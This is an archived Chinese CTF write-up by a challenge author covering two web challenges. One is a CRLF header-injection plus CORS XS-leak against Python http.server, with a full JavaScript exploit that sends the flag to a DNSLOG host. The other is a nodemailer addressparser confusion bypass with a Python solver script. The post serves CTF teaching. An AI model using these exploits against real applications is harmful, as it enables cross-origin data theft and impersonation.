---
title: N1CTF Junior 2026 1/2 出题小记
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/n1ctf-junior-2026-1-2
published_at: '2026-01-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 这次依旧是出了两道题 posetman在预期范围内 但是notes差点零解，不得已上了hint是我没想到的 可能是大部分师傅都默认http.server 这种官方库应该不存在CRLF这种问题吧，，， 以下是wp Notes 题目提供了一个笔记应用，admin用户在初始化时会创建一个包含flag的笔记
license: 版权归原作者所有
content_hash: sha256:204d19df5952a59caa5514512d7a116fcdf686f16537d8cf3615c6641b4e832a
---

> **原文标题**：N1CTF Junior 2026 1/2 出题小记
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/n1ctf-junior-2026-1-2>
> **发布日期**：2026-01-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2026-01-27*

更新于
*2026-03-
15*

作者
*ENOCH*

*28~36 分钟*
阅读

这次依旧是出了两道题

posetman在预期范围内

但是notes差点零解，不得已上了hint是我没想到的

可能是大部分师傅都默认`http.server` 这种官方库应该不存在CRLF这种问题吧，，，

以下是wp

## **Notes**

题目提供了一个笔记应用，admin用户在初始化时会创建一个包含flag的笔记

我们需要让bot访问恶意链接来窃取flag

在 `app/handlers/notes.py` 中，`export_notes` 函数负责处理笔记的导出。它接收 `filename` 参数，并将其直接放入 `Content-Disposition` 响应头中

```python
    def export_notes(self, username, search_query, filename):
        # ...
        try:
            self.send_header('Content-Disposition', f'attachment; filename="{filename}"')
        except ValueError:
            pass
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Content-type", "application/json")
        # ...
        self.wfile.write(json.dumps(export_data, indent=2).encode())
```

而在 `http.server` 中，查看`send_header`的实现可知其存在 CRLF 问题

```python
def send_header(self, keyword, value):
    # ...
        self._headers_buffer.append(
            ("%s: %s\r\n" % (keyword, value)).encode('latin-1', 'strict'))
    # ...
```

这里完全没有对换行符等进行过滤，因此攻击者可以在 `filename` 参数中插入 `\r\n`，从而注入任意 HTTP 响应头

应用提供了一个搜索接口 `/api/search?q=...`，如果搜索命中，它会返回结果的 JSON 列表

正常情况下，由于同源策略的限制，攻击者控制的页面无法通过 `fetch` 等方法直接读取响应内容

但是，结合上述的 CRLF 注入漏洞，我们可以注入 CORS 请求头，从而允许跨域读取：

```http
Access-Control-Allow-Origin: <Attacker_Origin>
Access-Control-Allow-Credentials: true
```

原始header是：

```http
Content-Disposition: attachment; filename="<Input>"
```

我们需要闭合双引号，换行，注入 CORS 头，最后将原本后面自带的引号清理掉

```javascript
const ORIGIN = window.location.origin;
const PAYLOAD = `1"
Access-Control-Allow-Origin: ${ORIGIN}
Access-Control-Allow-Credentials: true
X-Padding: `;
const filename = encodeURIComponent(PAYLOAD).replace(/%0A/g, '%0d%0a');
```

注入后的响应头大致如下：

```http
Content-Disposition: attachment; filename="1"
Access-Control-Allow-Origin: http://attacker.com
Access-Control-Allow-Credentials: true
X-Padding: "
Content-type: application/json
...
```

有了CORS头后，我们就可以进行 xsleak 了

如果当前的 `data.results.length > 0`，说明搜索内容与flag匹配，然后按位爆破

exp：

```html
<script>
    const TARGET = "http://127.0.0.1:5000";
    const DNSLOG = "<dnslog>";
    const CHARSET = "_}abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    const ORIGIN = window.location.origin;
    const PAYLOAD = `1"
Access-Control-Allow-Origin: ${ORIGIN}
Access-Control-Allow-Credentials: true
X-Padding: `;
    const filename = encodeURIComponent(PAYLOAD).replace(/%0A/g, '%0d%0a');

    async function check(char, currentFlag) {
        const query = currentFlag + char;
        const url = `${TARGET}/api/search?q=${encodeURIComponent(query)}&filename=${filename}`;
        try {
            const response = await fetch(url, {credentials: 'include'});
            const data = await response.json();
            if (data.results && data.results.length > 0) {
                return true;
            }
        } catch (e) {
        }
        return false;
    }
​
    async function exploit() {
        let flag = "flag{";
        while (!flag.endsWith("}")) {
            let foundChar = false;
            for (let char of CHARSET) {
                const isFound = await check(char, flag);
                if (isFound) {
                    flag += char;
                    foundChar = true;
                    fetch(`${DNSLOG}/?flag=` + encodeURIComponent(flag));
                    break;
                }
            }
            if (!foundChar) break;
        }
        fetch(`${DNSLOG}/?final=` + encodeURIComponent(flag));
    }
    exploit();
</script>
```

将上述代码部署在公网服务器，提交 URL 给 bot，即可在 dnslog 中收到 flag

> 建议使用 firefox 进行本地测试，因为 chrome 的 Private Network Access 机制会阻止公网访问内网的请求，可能无法正常本地打通
>
> 另外， firefox 的安全限制似乎也要稍微宽松点

## **Postman**

题目是一个简单的邮件发送与接收系统

发送邮件的逻辑位于/send，通过检测解析后的用户名和邮箱解析结果来决定是否附带Flag

```javascript
const senderUser = USERS.find(u => u.username === senderUsername);
const recipientUser = USERS.find(u => u.username === recipientUsername);
if (!senderUser || !recipientUser) {
    return res.send("Error");
}
const rawFrom = `${senderUser.username} <${senderUser.email}>`;
const parsed = addressparser(rawFrom);
const len = parsed.length;
const senderEntry = parsed[len - 1];
if (!senderEntry) {
    return res.send("Error");
}
const resolvedEmail = senderEntry.address;
const resolvedUsername = senderEntry.name;
let finalContent = content;
if (resolvedEmail === ADMIN_EMAIL && resolvedUsername === ADMIN_USERNAME) {
    finalContent += `\n\nAdmin's flag: ${FLAG}`;
}
```

这里将用户名和邮箱进行拼接，规则是`{name} <{name}@test.com>`，并使用了`nodemailer/lib/addressparser`来解析拼接后的字符串

只需要同时让解析后发信者的用户名和邮箱分别为`Administrator`和`admin@admin.com`，即可在信件内容中加入flag

注册的WAF逻辑如下：

```javascript
const invalidChars = [' ',',','"',"'",'\\','/','`',';','%','<', '>','[',']','{','}','|',':'];
// ...
if (username.toLowerCase().includes("admin")) {
    return res.render('index', { page: 'login', error: "Username contains invalid characters." });
}
```

黑名单禁止了大部分特殊字符，同时检测了admin关键字

阅读`addressparser`的源码，发现`Tokenizer`中的`checkChar`函数会删除ASCII值小于33并且不是空格和`\t`的字符

```javascript
if (chr.charCodeAt(0) >= 0x21 || [' ', '\t'].includes(chr)) {
    // skip command bytes
    this.node.value += chr;
}
```

继续阅读解析规则后可知，在解析用户名和地址时，左括号`(`会开启注释模式，一直到闭合

并且当要解析的具体内容没有`<>`时，会尝试进行匹配

```javascript
if (!data.address.length) {
    for (...) {
        //匹配邮箱
        if (data.address.length) {break;}
        }
    }
```

也就是说，类似于`name name@test.com`会被正确解析

然后`\n`会被转化为空格

```javascript
if (chr === '\n') {
    chr = ' ';
}
```

结合以上分析，便可构造出如下用户名：

`Ad\vministrator\nad\vmin@ad\vmin.com(`

后端拼接后的字符串变为：

```
Ad\vministrator\nad\vmin@ad\vmin.com( <Ad\vministrator\nad\vmin@ad\vmin.com(@test.com>
```

其中`\v`会被删除，`\n`转化为空格，`(`会使后续内容无效

因此解析后会是

```json
{
    "address": "admin@admin.com",
    "name": "Administrator"
}
```

然后给自己发送信件，即可拿到flag

exp：

```python
import requests
import re
​
url = "http://localhost:5000"
​
def register(username, password):
    data = {
        "username": username,
        "password": password
    }
    response = requests.post(f"{url}/register", data=data)
    return response.text
​
def send(session, to, subject, body):
    data = {
        "recipientUsername": to,
        "subject": subject,
        "content": body
    }
    response = session.post(f"{url}/send", data=data)
    return response.text
​
def login(username, password):
    session = requests.Session()
    data = {
        "username": username,
        "password": password
    }
    response = session.post(f"{url}/login", data=data)
    return session, response.text
​
def check(session):
    response = session.get(f"{url}/")
    try:
        flag = re.findall(r'flag\{.*?\}', response.text)[0]
    except IndexError:
        flag = "Flag not found"
    return flag
​
if __name__ == "__main__":
    username = "Ad\vministrator\nad\vmin@ad\vmin.com("
    password = "1"
    register(username, password)
    session, _ = login(username, password)
    print(session.cookies.get_dict())
    send(session, username, "1", "1")
    print(check(session))
```

[wp,](/categories/wp)
[文章](/categories/article)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

XS-Leak学习记录----前置知识](/archives/xsleak-before-learning)
[上一篇

SECCON CTF 14 Quals](/archives/seccon-ctf-14-quals)
